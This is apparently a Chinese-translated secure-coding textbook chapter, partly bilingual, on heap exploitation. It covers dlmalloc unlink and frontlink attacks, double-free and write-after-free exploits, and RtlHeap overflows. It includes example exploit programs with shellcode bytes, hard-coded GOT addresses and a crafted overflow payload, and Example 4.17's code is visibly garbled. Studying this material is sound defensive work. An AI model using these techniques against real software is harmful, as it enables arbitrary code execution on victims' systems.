Doug Lea 的 malloc 管理堆并提供标准内存管理（参见“C.标准内存管理函数”）。在 dlmalloc 中，内存块要么分配给进程，要么是空闲的。图 4.3 显示了已分配块和空闲块的结构。已分配块和空闲块的前 4 字节包含前一个相邻块的大小（如果它是空闲的），或者前一个块的最后 4 字节用户数据（如果它是已分配的）。

![](img/306ff08bf9633cc820247ee762b7c9da_120_0.png)

### 图 4.3. 已分配块和空闲块的结构

空闲块组织成双向链表。空闲块包含指向其所属列表中下一个和前一个块的前向和后向指针。这些指针占用与已分配块中的用户数据相同的 8 字节内存。块大小存储在空闲块的最后 4 字节中，从而可以合并相邻的空闲块以避免内存碎片化。

已分配块和空闲块都使用 PREV_INUSE 位（图中用 P 表示）来指示前一个块是否已分配。因为块大小始终是 2 字节的倍数，所以块大小始终是偶数，低阶位未使用。这允许将 PREV_INUSE 位存储在块大小的低阶位中。如果 PREV_INUSE 位被清除，当前块大小前面的 4 字节包含前一个块的大小，并可用于查找该块的开头。

在 dlmalloc 中，空闲块被排列在循环双向链表（或称为桶）中。每个双向链表都有一个头部，包含指向列表中第一个和最后一个块的前向和后向指针，如图 4.4 所示。列表中最后一个块的前向指针和第一个块的后向指针都指向头部元素。当列表为空时，头部的指针引用头部本身。

![](img/306ff08bf9633cc820247ee762b7c9da_120_1.png)

### 图 4.4. 空闲列表双向链表结构

每个桶保存特定大小（或大小范围）的块，以便可以快速找到大小合适的块。对于较小的大小，桶包含同一大小的块。随着大小增加，桶中的大小范围也会增加。对于不同大小的桶，块按降序排列。还有一个用于最近释放块的桶，它充当缓存。此桶中的块在被移动到常规桶之前会有一次重新分配的机会。

内存块在 free() 操作期间合并。如果要释放的块前面紧邻的块是空闲的，则将其从双向链表中移除，并与正在释放的块合并。然后，如果要释放的块后面紧邻的块是空闲的，则将其从双向链表中移除，并与正在释放的块合并。生成的合并块被放置在适当的桶中。

在示例 4.13 中，`unlink()` 宏用于从双向链表中移除一个块。在内存合并时以及当块因为已分配给用户而从空闲列表中移除时，都会使用它。

### 示例 4.13. unlink() 宏

单击此处查看代码图像

```
#define unlink(P, BK, FD) { \
FD = P->fd; \
BK = P->bk; \
FD->bk = BK; \
BK->fd = FD; \
}
```

理解此宏工作原理的最简单方法是查看示例。图 4.5 显示了 `unlink()` 宏如何支持释放处理。指针 `P` 标识要取消链接的内存块。该块包含指向列表中下一个块的前向指针和指向列表中前一个块的后向指针，如块左侧的箭头所示。显示了所有三个块。`unlink()` 的步骤 1 将 `FD` 赋值，使其指向列表中的下一个块。步骤 2 将 `BK` 赋值，使其指向列表中的前一个块。在步骤 3 中，前向指针（`FD`）用指向要取消链接的块前面的块的指针替换列表中下一个块的后向指针。最后，在步骤 4 中，后向指针（`BK`）用指向下一个块的指针替换列表中前面的块的前向指针。

![](img/306ff08bf9633cc820247ee762b7c9da_121_0.png)

## 堆上的缓冲区溢出

动态分配的内存容易发生缓冲区溢出。利用堆上的缓冲区溢出通常被认为比破坏栈更困难。Viega 和 McGraw 描述了一个利用，该利用溢出堆中的缓冲区以覆盖具有安全影响的第二个堆变量 [Viega 2002]。因为这种幸运的发现似乎不太可能，堆上的缓冲区溢出并不总是得到适当处理，开发者采用的解决方案可以防范栈破坏攻击，但不能防范堆上的缓冲区溢出。

然而，有一些众所周知的技术，不难调整以利用动态内存管理中的常见编程缺陷。例如，缓冲区溢出可用于损坏内存管理器使用的数据结构以执行任意代码。本节中描述的 unlink 和 frontlink 技术都可用于此目的。




unlink技术最初由Solar Designer提出，并成功用于攻击使用dlmalloc的Netscape浏览器、traceroute和slocate的版本[Solar 2000]。

unlink技术用于利用缓冲区溢出来操纵内存块上的边界标记，以诱骗`unlink()`宏将4字节数据写入任意位置。例如，示例4.14所示的程序易受缓冲区溢出攻击，可使用此技术进行利用。

易受攻击的程序分配三个内存块（第5–7行）。程序接受一个单字符串参数，该参数被复制到`first`中（第8行）。此无界的`strcpy()`操作易受缓冲区溢出攻击。边界标记可以被超过`first`长度的字符串参数覆盖，因为`second`的边界标记位于第一个缓冲区之后。

### 示例4.14. 使用unlink技术进行利用的易受攻击代码

单击此处查看代码图像

```
01 #include <stdlib.h>
02 #include <string.h>
03 int main(int argc, char *argv[]) {
04     char *first, *second, *third;
05     first = malloc(666);
06     second = malloc(12);
07     third = malloc(12);
08     strcpy(first, argv[1]);
09     free(first);
10     free(second);
11     free(third);
12     return(0);
13 }
```

复制参数（并可能执行其他处理）后，程序调用`free()`（第9行）来释放第一个内存块。图4.6显示了第一次调用`free()`时堆的内容。

![](img/306ff08bf9633cc820247ee762b7c9da_122_0.png)

### 图4.6. 第一次调用free()时的堆内容

如果第二个块未分配，`free()`操作将尝试将其与第一个块合并。为了确定第二个块是否未分配，`free()`检查第三个块的`PREV_INUSE`位。第三个块的位置通过将第二个块的大小加到其起始地址来确定。在正常操作期间，第三个块的`PREV_INUSE`位被设置，因为第二个块仍然已分配，如图4.7所示。

![](img/306ff08bf9633cc820247ee762b7c9da_123_0.png)

### 图4.7. 第三个块的PREV_INUSE位已设置

因此，第一个块和第二个块不会合并。

由于易受攻击的缓冲区分配在堆上而非栈上，攻击者不能简单地覆盖返回地址来利用漏洞并执行任意代码。攻击者可以覆盖与第二个内存块关联的边界标记，如图4.8所示，因为该边界标记位于第一个块末尾之后。第一个块的大小（672字节）是请求的666字节大小加上4字节大小字段，向上舍入到下一个8字节倍数的结果。

![](img/306ff08bf9633cc820247ee762b7c9da_123_1.png)

### 图4.8. 缓冲区溢出覆盖边界标记

图4.9显示了可用于覆盖第二个块边界标记的恶意参数。此参数覆盖第二个块中的前一个大小字段、块大小以及前向和后向指针——改变了free()调用（第9行）的行为。特别是，第二个块中的大小字段被覆盖为值–4，因此当free()尝试通过将大小字段加到第二个块的起始地址来确定第三个块的位置时，它反而减去4。Doug Lea的malloc现在错误地认为下一个连续块的起始位置在第二个块起始位置之前4字节处。

![](img/306ff08bf9633cc820247ee762b7c9da_124_0.png)

### 图4.9. unlink技术中使用的恶意参数

当然，恶意参数确保dlmalloc查找PREV_INUSE位的位置被清除，诱骗dlmalloc认为第二个块未分配——因此free()操作调用unlink()宏来合并两个块。

图4.10显示了调用unlink()宏时第二个块的内容。unlink的第一行FD = P->fd，将P->fd中的值（作为恶意参数的一部分提供）赋给FD。unlink()宏的第二行BK = P->bk，将P->bk的值（也由恶意参数提供）赋给BK。unlink()宏的第三行FD->bk = BK，用bk的值覆盖FD + 12（结构中bk字段的偏移量）指定的地址。换句话说，unlink()宏将攻击者提供的4字节数据写入攻击者提供的4字节地址。

| 第一个块 | 如果未分配，前一个块的大小 | |
| --- | --- | --- |
| | 块大小 = 672 | P |
| | 664字节 | |
| 第二个块 | 伪造的大小字段 | 0 |
| | 块大小 = -4 | 0 |
| | fd | |
| | bk | |
| 第三个块 | 4字节 | |
| | 块大小（字节） | 1 |
| | ... | |

### 图4.10. 第二个块中的内存

一旦攻击者能够将4字节数据写入任意地址，使用易受攻击程序的权限执行任意代码就变得相对简单。例如，攻击者可以提供栈上返回指针的地址，并使用unlink()宏将该地址覆盖为恶意代码的地址。另一种可能性是将易受攻击程序调用的函数地址覆盖为恶意代码的地址。例如，攻击者可以检查可执行映像以找到free()库调用的跳转槽地址。在ELF二进制格式中这是可能的，因为全局偏移表（GOT）是可写的。当使用Windows二进制格式时，无法覆盖等效信息。

地址-12包含在恶意参数中，以便unlink()方法将free()库调用的地址覆盖为shellcode的地址。然后，shellcode作为free()调用的结果被执行（易受攻击程序的第10行）。shellcode跳过前12字节，因为当unlink()进行赋值BK->fd = FD时，这部分内存被覆盖。BK->fd的值引用shellcode地址加8；因此，shellcode的第9到12字节被覆盖。

利用堆上的缓冲区溢出并不特别困难。此利用中最困难的部分是确定第一个块的大小，以便可以精确覆盖第二个参数的边界标记。为此，攻击者可以将request2size(req, nb)宏从dlmalloc复制并粘贴到其利用代码中，并使用此宏来计算块的大小。

### 4.7. 双重释放漏洞

Doug Lea的malloc也易受双重释放漏洞影响。这种类型的漏洞源于在两次free操作之间未重新分配的情况下两次释放同一内存块。

要使双重释放利用成功，必须满足两个条件。要释放的块在内存中必须是隔离的（即，相邻块必须已分配，因此不会发生合并），并且要放置该块的bin必须为空。

图4.11显示了一个空bin和一个已分配的内存块。因为它是空的，所以bin的前向和后向指针是自引用的。bin和块之间没有链接，因为块已分配。

![](img/306ff08bf9633cc820247ee762b7c9da_125_0.png)

### 图4.11. 空bin和已分配块

引用P的内存块被释放后，图4.12再次显示了这些数据结构。free()函数使用示例4.15中显示的frontlink代码段将空闲块添加到bin中。

![](img/306ff08bf9633cc820247ee762b7c9da_126_0.png)

### 图4.12. 具有单个空闲块的bin

### 示例4.15. frontlink代码段

单击此处查看代码图像

```
01 BK = bin;
02 FD = BK->fd;
03 if (FD != BK) {
04 while (FD->fd != BK && S < chunksize(FD)) {
05 FD = FD->fd;
06 }
07 BK = FD->bk;
08 }
09 P->bk = BK;
10 P->fd = FD;
11 FD->bk = BK->fd = P;
```

释放内存块时，必须将其链接到适当的双向链表中。在某些版本的dlmalloc中，这是由frontlink代码段执行的。frontlink代码段在相邻块合并后执行。块按大小降序存储在双向链表中。

攻击者提供内存块的地址，并安排该内存块的前4字节包含可执行代码（即跳转到shellcode的指令）。这是通过将这些指令写入内存中前一个块的最后4字节来完成的。（请记住，如图4.3所示，前一个块（如果已分配）的最后4字节数据与当前块重叠。）

frontlink代码段执行后，bin的前向和后向指针引用释放的块，块的前向和后向指针引用bin。这是预期的行为，因为我们现在有一个包含空闲块的双向链表。

但是，如果引用P的内存块被释放第二次，数据结构将被损坏。如图4.13所示，bin的前向和后向指针仍然引用该块，但块的前向和后向指针变为自引用。





![](img/306ff08bf9633cc820247ee762b7c9da_127_0.png)

### Figure 4.13. Corrupted data structures after second call of free()
### 图 4.13. 第二次调用 free() 后的损坏数据结构

If the user requests a memory chunk of the same size as the self-referential chunk, the memory allocator will attempt to allocate a chunk from the same bin. Because the bin's forward pointer still references the chunk, it can be found and returned to the user. However, invoking the `unlink()` macro to remove the chunk from the bin leaves the pointers unchanged. Instead of the chunk being removed from the bin, the data structures remain exactly as they appeared in the figure before the memory allocation request. As a result, if additional requests are made to allocate a chunk of the same size, the same chunk is returned to the user over and over again. Once the data structures have been corrupted in this manner, `malloc()` can be exploited to execute arbitrary code.

如果用户请求与自引用块大小相同的内存块，内存分配器将尝试从同一桶中分配一个块。因为该桶的前向指针仍然引用该块，所以可以找到它并将其返回给用户。但是，调用 `unlink()` 宏从桶中移除该块会使指针保持不变。该块并未从桶中移除，数据结构保持与内存分配请求前图中所示完全相同。因此，如果提出额外请求分配相同大小的块，同一个块会一遍又一遍地返回给用户。一旦数据结构以这种方式损坏，`malloc()` 就可以被利用来执行任意代码。

### Example 4.16. Double-Free Exploit Code
### 示例 4.16. 双重释放漏洞利用代码

Click here to view code image
单击此处查看代码图像

```
static char *GOT_LOCATION = (char *)0x0804c98c;
static char shellcode[] =
    "\xeb\x0c\xc3jump12chars" // jump *
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
int main(void) {
    int size = sizeof(shellcode);
    char *first, *second, *third, *fourth;
    char *fifth, *sixth, *seventh;
    shellcode_location = malloc(size);
    strcpy(shellcode_location, shellcode);
    first = malloc(256);
    second = malloc(256);
    third = malloc(256);
    fourth = malloc(256);
    free(first);
    free(third);
    fifth = malloc(128);
    free(first);
    free(first); // double-free
    sixth = malloc(256);
    *((char **)(sixth+4)) = GOT_LOCATION-12;
    *((char **)(sixth+4)) = shellcode_location;
    seventh = malloc(256);
    strcpy(fifth, "something");
    return 0;
}
```

When first is initially freed (line 16), it is put into a cache bin rather than a regular one. Freeing the third chunk moves the first chunk to a regular bin. Allocating the second and fourth chunks prevents the third chunk from being consolidated. Allocating the fifth chunk on line 18 causes memory to be split off from the third chunk, and as a side effect, the first chunk is moved to a regular bin (its one chance to be reallocated from the cache bin has passed). Memory is now configured so that freeing the first chunk a second time (line 19) sets up the double-free vulnerability. When the sixth chunk is allocated on line 20, malloc() returns a pointer to the same chunk referenced by first. The GOT address of the strcpy() function (minus 12) and the shellcode location are copied into memory (lines 21–22); then the same memory chunk is allocated yet again as the seventh chunk on line 23. This time, when the chunk is allocated, the unlink() macro copies the address of the shellcode into the address of the strcpy() function in the global offset table (and overwrites a few bytes near the beginning of the shellcode). When strcpy() is called on line 24, control is transferred to the shellcode.

当 first 首次被释放（第 16 行）时，它被放入缓存桶而非普通桶。释放第三个块会将 first 块移动到普通桶。分配第二个和第四个块可防止第三个块被合并。第 18 行分配第五个块会导致内存从第三个块中分离出来，作为副作用，first 块被移动到普通桶（其从缓存桶重新分配的唯一机会已错过）。现在内存已配置好，以便第二次释放 first 块（第 19 行）设置双重释放漏洞。当第 20 行分配第六个块时，malloc() 返回指向 first 引用的同一块的指针。strcpy() 函数的 GOT 地址（减去 12）和 shellcode 位置被复制到内存中（第 21–22 行）；然后同一内存块在第 23 行再次作为第七个块被分配。这一次，当块被分配时，unlink() 宏将 shellcode 的地址复制到全局偏移表中 strcpy() 函数的地址处（并覆盖 shellcode 开头附近的几个字节）。当第 24 行调用 strcpy() 时，控制权转移到 shellcode。

These vulnerabilities are difficult to exploit because of the precise memory configuration required and because exploit details vary from one heap implementation to another. Although Example 4.16 combines elements of the vulnerable code with exploit code and addresses have been hard-coded, real-world examples of vulnerable code exist and have been successfully exploited. For example, servers that remain resident in memory and can be manipulated by successive calls are susceptible to these exploits.

这些漏洞难以利用，因为需要精确的内存配置，并且利用细节因堆实现而异。尽管示例 4.16 将易受攻击的代码与利用代码结合在一起，并且地址已被硬编码，但现实世界中存在易受攻击的代码示例，并且已被成功利用。例如，驻留在内存中并可通过连续调用进行操纵的服务器容易受到这些利用。

Most modern heap managers now implement safe unlinking, which indirectly solves the exploitability of double-frees by adding checks that ensure the invariants of a double-linked list. Checking these invariants before the unlinking process makes it possible to detect corruption of the data structures at the earliest opportunity [Microsoft 2009]. Nonetheless, double-frees must still be avoided.

大多数现代堆管理器现在实现了安全 unlink，通过添加确保双向链表不变式的检查，间接解决了双重释放的可利用性。在 unlink 过程之前检查这些不变式，可以在最早的机会检测数据结构的损坏 [Microsoft 2009]。尽管如此，仍必须避免双重释放。

## Writing to Freed Memory
## 写入已释放内存

Another common security flaw is to write to memory that has already been freed. Example 4.17 shows how writing to freed memory can lead to a vulnerability, using a program that is almost identical to the double-free exploit code from Example 4.16. However, instead of freeing the first chunk twice, this program simply writes to the first chunk on lines 18 and 19 after it has been freed on line 15. The setup is exactly the same as the double-free exploit. The call to malloc() on line 20 replaces the address of strcpy() with the address of the shellcode, and the call to strcpy() on line 21 invokes the shellcode.

另一个常见的安全缺陷是向已释放的内存写入数据。示例 4.17 展示了如何向已释放内存写入数据会导致漏洞，使用的程序与示例 4.16 中的双重释放漏洞利用代码几乎相同。但是，该程序不是两次释放第一个块，而是在第 15 行释放后，在第 18 行和第 19 行向第一个块写入数据。设置与双重释放漏洞利用完全相同。第 20 行对 malloc() 的调用将 strcpy() 的地址替换为 shellcode 的地址，第 21 行对 strcpy() 的调用触发 shellcode。

### Example 4.17. Overwriting Freed Memory Exploit
### 示例 4.17. 覆盖已释放内存漏洞利用

Click here to view code image
单击此处查看代码图像

```
01 static char *GOT_LOCATION = (char *)0x08048c98;
02 static char shellcode[] =
03 "\xeb\x0c\x31\xc0\xb0\x17\x31\xdb\xcd\x80"
04 "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
05 int main(void);
06 {
07 int *first = (int *)malloc(0x20);
08 char *first_location = shellcode;
09 char *first,*second,*third,*fourth,*fifth,*sixth;
10 shellcode_location = malloc(size);
11 strcpy(shellcode_location, shellcode);
12 first = malloc(256);
13 second = malloc(256);
14 third = malloc(256);
15 fourth = malloc(256);
16 free(first);
17 free(third);
18 fifth = malloc(128); // sets up initial conditions
19 *((char **)first+0) = GOT_LOCATION - 12;
20 *((char **)first+4) = shellcode_location;
21 sixth = malloc(256);
22 strcpy(fifth, "something");
23 return 0;
24 }
```

## RtlHeap
## RtlHeap

Applications developed using dlmalloc are not the only applications susceptible to heap-based vulnerabilities. Applications developed using Microsoft’s RtlHeap can also be susceptible to exploitation when the memory management API is used incorrectly.

使用 dlmalloc 开发的应用程序并非唯一容易受到基于堆的漏洞影响的应用程序。当内存管理 API 使用不当时，使用 Microsoft 的 RtlHeap 开发的应用程序也可能容易受到利用。

Figure 4.14 shows five sets of memory management APIs in Win32. Each was designed to be used independently of the others.

图 4.14 显示了 Win32 中的五组内存管理 API。每组都设计为独立于其他组使用。

![](img/306ff08bf9633cc820247ee762b7c9da_129_0.png)

Figure 4.14. Win32 memory management APIs (Source: [Kath 1993])
图 4.14. Win32 内存管理 API（来源：[Kath 1993]）

## Virtual Memory API
## 虚拟内存 API

Windows NT employs a page-based virtual memory system that uses 32-bit linear addressing. Internally, the system manages all memory in 4,096-byte segments called pages [Kath 1993]. Virtual memory management functions in Win32 allow you to directly manage virtual memory in Windows NT. Each process's user address space is divided into regions of memory that are either reserved, committed, or free virtual addresses. A region is a contiguous range of addresses in which the protection, type, and base allocation of each address is the same. Each region contains one or more pages of addresses that also carry protection and pagelock flag status bits. The virtual memory management functions provide capabilities for applications to alter the state of pages in the virtual address space. An application can change the type of memory from committed to reserved or change the protection from read-write to read-only to prevent access to a region of addresses. An application can lock a page into the working set for a process to minimize paging for a critical page of memory. The virtual memory functions are low-level functions that are relatively fast but lack many high-level features.

Windows NT 采用基于页的虚拟内存系统，使用 32 位线性寻址。在内部，系统将所有内存管理为称为页的 4,096 字节段 [Kath 1993]。Win32 中的虚拟内存管理函数允许您直接管理 Windows NT 中的虚拟内存。每个进程的用户地址空间被分为保留、提交或空闲虚拟地址的内存区域。区域是一组连续的地址范围，其中每个地址的保护、类型和基础分配相同。每个区域包含一个或多个页的地址，这些地址还携带保护和页锁定标志状态位。虚拟内存管理函数为应用程序提供了更改虚拟地址空间中页状态的功能。应用程序可以将内存类型从提交更改为保留，或将保护从读写更改为只读，以防止访问一组地址。应用程序可以将页锁定到进程的工作集中，以尽量减少关键内存页的分页。虚拟内存函数是低级函数，速度相对较快，但缺乏许多高级功能。

## Heap Memory API
## 堆内存 API

The Heap Memory API allows you to create multiple dynamic heaps by calling HeapCreate(). You must specify the maximum size of the heap so that the function knows how much address space to reserve. The HeapCreate() function returns a unique handle to identify each heap. Every process has a default heap. The Win32 subsystem uses the default heap for all global and local memory management functions, and the C runtime (CRT) library uses the default heap for supporting malloc functions. The GetProcessHeap() function returns the handle of the default heap.

堆内存 API 允许您通过调用 HeapCreate() 创建多个动态堆。您必须指定堆的最大大小，以便函数知道要保留多少地址空间。HeapCreate() 函数返回一个唯一句柄来标识每个堆。每个进程都有一个默认堆。Win32 子系统使用默认堆来执行所有全局和本地内存管理函数，C 运行库 (CRT) 使用默认堆来支持 malloc 函数。GetProcessHeap() 函数返回默认堆的句柄。

## Local, Global Memory API
## 本地、全局内存 API

The local and global memory management functions exist in Win32 for backward compatibility with Windows version 3.1. Windows memory management does not provide separate local and global heaps.

本地和全局内存管理函数存在于 Win32 中，以与 Windows 3.1 版本保持向后兼容性。Windows 内存管理不提供单独的本地和全局堆。

## CRT Memory Functions
## CRT 内存函数

Managing memory in Windows before Win32 involved much fear and uncertainty about using the CRT library. The CRT library in Win32 is implemented using the same default heap manager as the global and local memory management functions and can be safely used for managing heap memory—particularly when portability is a concern.

在 Win32 之前，在 Windows 中管理内存涉及对使用 CRT 库的许多担忧和不确定性。Win32 中的 CRT 库使用与全局和本地内存管理函数相同的默认堆管理器实现，可以安全地用于管理堆内存——特别是在可移植性是一个问题时。

## Memory-Mapped File API
## 内存映射文件 API

Memory-mapped files permit an application to map its virtual address space directly to a file on disk. Once a file is memory mapped, accessing its content is reduced to dereferencing a pointer.

内存映射文件允许应用程序将其虚拟地址空间直接映射到磁盘上的文件。一旦文件被内存映射，访问其内容就归结为解引用指针。

## RtlHeap Data Structures
## RtlHeap 数据结构

RtlHeap is the memory manager on Windows operating systems. RtlHeap uses the virtual memory API and implements the higher-level local, global, and CRT memory functions. RtlHeap is at the heart of most application-level dynamic memory management on Windows operating systems. However, like most software, RtlHeap is constantly evolving, so different Windows versions often have different RtlHeap implementations that behave somewhat differently. As a result, developers need to code Windows applications assuming the least secure RtlHeap implementation among target platforms. To understand how misuse of memory management APIs can result in software vulnerabilities, it is necessary to understand some of the internal data structures used to support dynamic memory management in Win32, including the process environment block, free lists, look-aside lists, and memory chunk structures.

RtlHeap 是 Windows 操作系统上的内存管理器。RtlHeap 使用虚拟内存 API 并实现更高级别的本地、全局和 CRT 内存函数。RtlHeap 是 Windows 操作系统上大多数应用程序级动态内存管理的核心。然而，像大多数软件一样，RtlHeap 在不断发展，因此不同的 Windows 版本通常具有行为略有不同的不同 RtlHeap 实现。因此，开发人员需要在编写 Windows 应用程序时，假设目标平台中最不安全的 RtlHeap 实现。要了解内存管理 API 的误用如何导致软件漏洞，有必要了解用于支持 Win32 中动态内存管理的一些内部数据结构，包括进程环境块、空闲链表、查侧链表和内存块结构。

## Process Environment Block
## 进程环境块

Information about RtlHeap data structures is stored in the process environment block (PEB). The PEB structure maintains

关于 RtlHeap 数据结构的信息存储在进程环境块 (PEB) 中。PEB 结构维护



每个进程的全局变量。PEB 被每个进程线程环境块（TEB）引用，而 TEB 又由 fs 寄存器引用。在 Windows XP Service Pack 2 之前的操作系统版本中，PEB 对系统中每个进程都有固定地址 0x7FFDF000。PEB 不位于默认地址的唯一情况是系统配置为为用户模式应用程序保留 3GB 而不是默认的 2GB。PEB 结构由 NTInternals.net 团队记录 [Nowak 2004]。可以使用他们对 PEB 结构的定义来检索有关堆数据结构的信息，包括堆的最大数量、实际堆数量、默认堆的位置以及指向包含所有堆位置的数组的指针。这些数据结构之间的关系如图 4.15 所示。

- 6. 在 XP Service Pack 2 中，PEB 位置不再固定。PEB 靠近旧地址，但可能会移动几个页面。

![](img/306ff08bf9633cc820247ee762b7c9da_130_0.png)

### 图 4.15. 进程环境块和堆结构

### 空闲列表

Matt Conover [Conover 2004, 1999] 和 Oded Horovitz [Horovitz 2002] 已记录了许多与使用 RtlHeap 讨论安全问题相关的堆数据结构。这些结构中最重要的是一个由 128 个双向链表组成的数组，位于堆起始处偏移 0x178 处（即 HeapCreate() 返回的地址）。我们将此数组称为 FreeList[]。RtlHeap 使用这些列表来跟踪空闲块。

FreeList[] 是 LIST_ENTRY 结构的数组，其中每个 LIST_ENTRY 表示双向链表的头。LIST_ENTRY 结构在 winnt.h 中定义，由一个前向链接（flink）和一个后向链接（blink）组成。每个列表管理特定大小的空闲块。块大小等于表行索引乘以 8 字节。FreeList[0] 是一个例外，包含大于 1,024 字节但小于虚拟分配阈值的缓冲区。

此列表中的空闲块按从小到大的顺序排序。图 4.16 显示了运行时的 FreeList[] 数据结构。当前，与此数据结构关联的堆包含八个空闲块。其中两个块长度为 16 字节，维护在存储于 FreeList[2] 的链表上。另外两个各 48 字节的块维护在 FreeList[6] 的链表上。在这两种情况下，您都可以看到块大小与数组中空闲列表位置之间的关系得以保持。最后四个大小为 1,400、2,000、2,000 和 2,408 字节的空闲块均大于 1,024，并按递增大小顺序维护在 FreeList[0] 上。

![](img/306ff08bf9633cc820247ee762b7c9da_130_1.png)

![](img/306ff08bf9633cc820247ee762b7c9da_130_2.png)

### 图 4.16. FreeList 数据结构（来源：[Conover 2004]）

创建新堆时，空闲列表最初为空。（当列表为空时，前向和后向链接指向列表头。）一旦分配第一个内存块，情况就会发生变化。页面中未作为第一个块的一部分分配或用于堆控制结构的内存会被添加到空闲列表。对于相对较小的分配（小于 1,472 字节），大小超过 1,024 字节的空闲块会被放置在 FreeList[0] 中。后续分配从此空闲块中切分，前提是有足够的可用空间。

### 查找旁路列表

如果未设置 HEAP_NO_SERIALIZE 标志且设置了 HEAP_GROWABLE 标志（默认情况），则在堆分配期间会在堆中创建 128 个额外的单链表查找旁路列表。这些查找旁路列表用于加速小块（小于 1,016 字节）的分配。查找旁路列表最初为空，仅在释放内存时增长。在检查空闲列表之前，会先检查查找旁路列表以查找合适的块。图 4.17 说明了一个包含两个空闲块的单链表查找旁路列表。堆分配例程会根据特定块大小的分配频率，自动调整要在查找旁路列表中存储的空闲块数量。某个大小的内存分配得越频繁，相应列表中可存储的该大小块的数量就越多。使用查找旁路列表可实现小内存块的相对快速分配。

![](img/306ff08bf9633cc820247ee762b7c9da_131_0.png)

### 图 4.17. 单链表查找旁路列表

### 内存块

图 4.18 显示了与 HeapAlloc() 或 malloc() 返回的每个内存块关联的控制结构或边界标记。该结构在 HeapAlloc() 返回的地址之前 8 字节处。

![](img/306ff08bf9633cc820247ee762b7c9da_131_1.png)

### 图 4.18. 已分配块边界标记（来源：[Conover 2004]）

自身和前一个块大小字段以内存结构中的四字数给出（暗示内存块是 8 字节的倍数）。忙标志用于指示块是已分配还是空闲。

- 7. 调试模式下的堆结构中存在代码发布版本中没有的其他字段。对于使用 malloc() 分配的内存，这包括一个额外的链表结构：

用户通过调用 free() 或 HeapFree() 释放的内存会被添加到该大小内存块的空闲列表中。空闲块的结构如图 4.19 所示。释放的内存保留在原位，块的前 8 字节用于存储指向同一大小的其他空闲块或列表头的前向和后向指针。用于存储前向和后向链接的内存是 HeapAlloc() 返回的用户可寻址内存的前 8 字节。除了将下一个块和前一个块的地址写入用户空间外，HeapFree() 调用还会清除标志字段中的忙位。

![](img/306ff08bf9633cc820247ee762b7c9da_131_2.png)

### 图 4.19. 空闲块（来源：[Conover 2004]）

### 缓冲区溢出

基于堆的利用通常涉及覆盖双向链表结构中使用的前向和后向指针。在正常堆处理过程中操纵修改后的列表结构可能导致覆盖地址，从而更改程序的执行流程并调用攻击者提供的代码。

示例 4.18 展示了如何利用 RtlHeap 中的缓冲区溢出来执行任意代码。此代码在第 9 行通过调用 HeapCreate() 创建一个初始大小为 0x1000、最大大小为 0x10000 的新堆。创建新堆简化了利用过程：我们确切地知道堆上发生了什么和没有发生什么。第 10 至 12 行分配了三个各种大小的块。这些块是连续的，因为没有适当大小的空闲块可能被代替分配。第 13 行释放 h2 在已分配内存中创建了一个空隙。此块被添加到空闲列表，意味着前 8 字节被替换为指向 128 字节块空闲列表头的前向和后向指针，并且忙标志被清除。从 h1 开始，内存现在按以下顺序排列：h1 块、空闲块和 h3 块。此示例利用在第 14 行发生的缓冲区溢出未做任何伪装。在此 memcpy() 操作中，malArg 的前 16 字节覆盖用户数据区。接下来的 8 字节覆盖空闲块的边界标志。在此情况下，利用仅保留现有信息，以免影响正常处理。malArg 中的接下来 8 字节覆盖指向下一个块和前一个块的指针。下一个块的地址被覆盖为要覆盖的地址减去 4 字节（在此情况下，栈上的返回地址）。前一个块的地址被覆盖为 shellcode 的地址。现在已为第 15 行对 HeapAlloc() 的调用做好准备，该调用会导致返回地址被 shellcode 的地址覆盖。之所以有效，是因为此对 HeapAlloc() 的调用请求的字节数与先前释放的块相同。结果，RtlHeap 从包含受损块的空闲列表中检索该块。当空闲块正在从双向链表空闲列表中移除时，返回地址被 shellcode 的地址覆盖。当 memcpy() 函数在第 21 行返回时，控制权传递给 shellcode。

### 示例 4.18. Windows 动态内存中缓冲区溢出的利用

单击此处查看代码图像

```
01 unsigned char shellcode[] = "\x90\x90\x90\x90\x90";
02 unsigned char malArg[] = "0123456789012345"
03 "\x08\x05\x00\x03\x00\x00\x00\x00\x00\x08\x00\x00"
04 "\x8b\xf5\x12\x00\x00\x00\x00\x00\x00\x00\x00";
05
06 void mem() {
07 HANDLE hp;
08 HLOCAL h1 = 0, h2 = 0, h3 = 0, h4 = 0;
09 hp = HeapCreate(0, 0x10000, 0x100000);
10 h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
11 h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 128);
12 h3 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
13 HeapFree(hp, 0, h2);
14 memcpy(h1, malArg, 32);
15 h4 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 128);
16 return;
17 }
18
19 int main(void) {
20 mem();
21 return 0;
22 }
```

此利用不够完美，因为第 15 行对 HeapAlloc() 调用的处理也会导致 shellcode 的前 4 字节被返回地址 \x8b\xf5\x12\x00 覆盖。这种覆盖给攻击者带来问题，因为控制权转移到此位置时，无法跳过或绕过这 4 字节。这意味着，在此示例中，返回地址在以小端格式写入内存时需要是可执行的。通常这些字节在执行时做什么并不重要，只要它们不导致故障。找到可用于将控制权转移到 shellcode 且本身也可执行的地址是可能的，但需要大量的试错。

与其试图找到可执行地址，不如采用替代方法：将异常处理程序的地址替换为 shellcode 的地址。您可能已经体验过，篡改堆结构中的指针——更多时候——会导致抛出异常。然而，攻击者可以利用抛出的异常将控制权转移到注入的 shellcode，如下一节所示。

### 缓冲区溢出（续）





基于堆的溢出漏洞利用（来自示例 4.18）要求被覆写的地址可执行。虽然这是可能的，但往往难以识别这样的地址。另一种方法是通过覆写异常处理程序的地址，随后触发异常来获得控制权。

示例 4.19 显示了另一个易受堆基溢出影响的程序，该溢出源于第 8 行的 strcpy()。该程序与示例 4.18 中显示的易受攻击程序不同之处在于，没有调用 HeapFree()。第 5 行创建了一个堆，第 7 行分配了一个单一块。此时，h1 周围的堆由段标头、随后为 h1 分配的内存、随后是段标尾组成。当第 8 行覆写 h1 时，产生的溢出会覆写段标尾，包括指向（前向和后向）FreeList[0] 上空闲列表起始位置的 LIST_ENTRY 结构。在我们之前的漏洞利用中，我们覆写了给定长度块的空闲列表中的指针。在这种情况下，只有当程序请求另一个相同大小的已释放块时，这些指针才会再次被引用。然而，在此漏洞利用中，这些指针很可能会在下一次调用 RtlHeap 时被引用——从而触发异常。

## 示例 4.19. 易受堆基溢出影响的程序

